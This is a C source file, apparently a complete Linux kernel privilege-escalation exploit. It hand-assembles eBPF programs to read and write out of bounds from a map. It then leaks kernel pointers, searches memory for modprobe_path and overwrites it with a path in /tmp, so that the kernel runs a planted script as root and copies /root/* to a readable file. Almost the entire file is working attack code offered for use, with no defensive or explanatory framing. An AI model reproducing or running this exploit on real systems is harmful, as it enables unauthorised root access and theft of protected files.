#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int main() {
    setbuf(stdout, NULL);
    puts("=== PWN ===");

    mfd = map_c();
    if (mfd < 0) { puts("map fail"); return 1; }

    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/p");
    system("chmod +x /tmp/p");

    /* Get heap pointer to estimate physical location */
    uint64_t heap = 0;
    for (int64_t off = -0x800; off < 0x200; off += 8) {
        uint64_t v = arb_read(off);
        if (v && (v >> 48) == 0xffff && (v >> 32) != 0xffffffff) {
            heap = v;
            break;
        }
    }
    if (!heap) { puts("no heap"); return 1; }

    printf("h=%lx\n", heap);

    /* Find kernel text pointer from BPF map struct (before value) */
    uint64_t kptr = 0;
    for (int64_t off = -0x200; off < 0; off += 8) {
        uint64_t v = arb_read(off);
        /* Look for kernel text pointer: 0xffffffff8XXXXXXX */
        if ((v >> 32) == 0xffffffff && ((v >> 24) & 0xff) >= 0x80) {
            printf("kptr @%ld = %lx\n", off, v);
            if (!kptr) kptr = v;
        }
    }

    if (!kptr) { puts("no kptr"); return 1; }

    /* Calculate kernel base (round down to 2MB alignment typical for KASLR) */
    uint64_t kbase = kptr & ~0x1fffffULL;
    /* modprobe_path offset in vmlinux = 0x12be1e0 */
    uint64_t mp_va = kbase + 0x12be1e0;
    printf("kbase=%lx mp_va=%lx\n", kbase, mp_va);

    /* Convert kernel VA to physmap offset */
    /* In x86_64, kernel .data at VA 0xffffffffXXX maps to phys ~0xXXX - kernel_phys_base */
    /* physmap at 0xffff888... maps physical directly */
    /* We need to find the physmap address that backs mp_va */

    /* Alternative: Calculate offset from heap (physmap) to mp (physmap) */
    /* Both heap and kernel data are in physmap, just at different physical addresses */
    /* physmap_base + phys_offset = VA for physmap addresses */

    /* heap VA is in physmap. mp_va is in kernel direct map. */
    /* We can't directly access mp_va via OOB from physmap heap. */
    /* Instead, we find where mp's physical page is in physmap. */

    /* Kernel text/data VA (0xffffffff8...) = physmap_base + kernel_phys_offset - 0x80000000 */
    /* Actually: kernel VA = 0xffffffff80000000 + (phys - kernel_phys_base) */
    /* So: phys = (kernel_VA - 0xffffffff80000000) + kernel_phys_base */

    /* Without knowing kernel_phys_base, we estimate from the difference */
    /* heap_phys = heap_VA - physmap_base */
    /* kernel_data_phys = mp_VA - 0xffffffff80000000 + kernel_phys_base */

    /* Get the physmap pointer from list_head at -136 */
    uint64_t list_ptr = arb_read(-136);
    printf("list@-136: %lx\n", list_ptr);

    /* The list points within our map. Calculate our map value's physmap position */
    /* list_head at -136 points to list_head in map struct */
    /* If we can use this as an anchor... */

    /* Try searching for "/sbin" string in kernel .data area */
    /* Kernel should be at lower physical addresses than heap */
    /* Try searching backwards from 0 */
    printf("Search backward for /sbin...\n");
    int found = 0;
    for (int64_t off = -0x1000; off >= -0x2000000 && !found; off -= 8) {
        uint64_t v = arb_read(off);
        /* Check for "/sbin" = first 5 bytes = 0x6e6962732f */
        if ((v & 0xFFFFFFFFFFULL) == 0x6e6962732fULL) {
            printf("Found /sbin @%ld = %lx\n", off, v);
            /* Check if it's modprobe specifically */
            uint64_t v2 = arb_read(off + 8);
            char *c = (char*)&v;
            char *c2 = (char*)&v2;
            printf("  next 8: %lx (%.8s%.8s)\n", v2, c, c2);
            if (c[5]=='/' && c[6]=='m') {
                printf("HIT - modprobe!\n");
                arb_write(off, 0x782f706d742fULL);
                system("/tmp/p 2>/dev/null");
                sleep(1);
                system("cat /tmp/f");
                system("cat /root/*");
                found = 1;
            }
        }
        if ((-off) % 0x400000 == 0) printf("@-%ldM\n", (-off)/0x100000);
    }
    if (!found) printf("Not found in -32MB\n");
    puts("done");
    system("cat /tmp/f 2>/dev/null");
    return 0;
}
